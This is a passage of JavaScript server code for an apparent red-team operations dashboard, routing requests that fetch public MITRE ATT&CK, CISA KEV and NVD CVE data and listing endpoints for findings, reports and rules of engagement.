      // REAL API: MITRE ATT&CK Framework
      if (path === '/api/external/mitre-attack' && method === 'GET') {
        const mitreData = await fetchMITREATTCKSTIX();
        return Response.json({
          source: 'MITRE ATT&CK STIX Data via GitHub (REAL)',
          endpoint: 'https://raw.githubusercontent.com/mitre-attack/attack-stix-data/',
          data: mitreData ? { techniquesCount: Array.isArray(mitreData?.objects) ? mitreData.objects.length : 'loaded' } : null,
          raw: mitreData,
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // REAL API: Navigator Layers
      if (path === '/api/external/navigator-layers' && method === 'GET') {
        const layers = await fetchNavigatorLayers();
        return Response.json({
          source: 'MITRE ATT&CK Navigator Layers (REAL)',
          endpoint: 'https://raw.githubusercontent.com/mitre-attack/attack-navigator/',
          data: layers,
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // REAL API: CISA KEV
      if (path === '/api/external/cisa-kev' && method === 'GET') {
        const kevData = await fetchCISAKEVRedTeam();
        return Response.json({
          source: 'CISA Known Exploited Vulnerabilities (REAL)',
          data: kevData,
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // REAL API: Recent CVEs
      if (path === '/api/external/cves' && method === 'GET') {
        const keyword = url.searchParams.get('keyword') || undefined;
        const cveData = await fetchRecentCVEs(keyword);
        return Response.json({
          source: 'NVD CVE Database (REAL)',
          keyword,
          data: cveData,
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // REAL API: Aggregate All Intel
      if (path === '/api/external/threat-intel' && method === 'GET') {
        const intel = await aggregateRedTeamIntel();
        return Response.json({
          source: 'Aggregated Red Team Intelligence (Multiple REAL APIs)',
          apisQueried: ['MITRE ATT&CK', 'Navigator Layers', 'CISA KEV', 'NVD CVE'],
          ...intel,
          timestamp: new Date().toISOString()
        }, { headers: corsHeaders });
      }

      // Default 404
      return Response.json({
        error: 'Endpoint not found',
        endpoints: [
          'GET /health',
          'GET /api/ttps',
          'GET /api/ttps/:id',
          'POST /api/ttps/search',
          'GET /api/operations/current',
          'GET /api/operations/metrics',
          'POST /api/operations/calculate-metrics',
          'GET /api/operations/killchain',
          'GET /api/operations/timeline',
          'POST /api/operations/timeline',
          'GET /api/operations/findings',
          'POST /api/operations/findings',
          'PATCH /api/operations/findings/:id',
          'GET /api/reports/executive-summary',
          'GET /api/reports/technical',
          'GET /api/mitre/navigator-export',
          'GET /api/team',
          'GET /api/roe',
          'GET /api/dashboard'
        ]
      }, { status: 404, headers: corsHeaders });

    } catch (error) {
      console.error('Error:', error);
      return Response.json({
        error: 'Internal server error',
        message: error instanceof Error ? error.message : 'Unknown error'
      }, { status: 500, headers: corsHeaders });
    }
  }
});

console.log(`🔴 Red Team Operations Center running on http://localhost:${PORT}`);
console.log(`   Features: Real TTP Database, Metrics Calculation, Report Generation`);
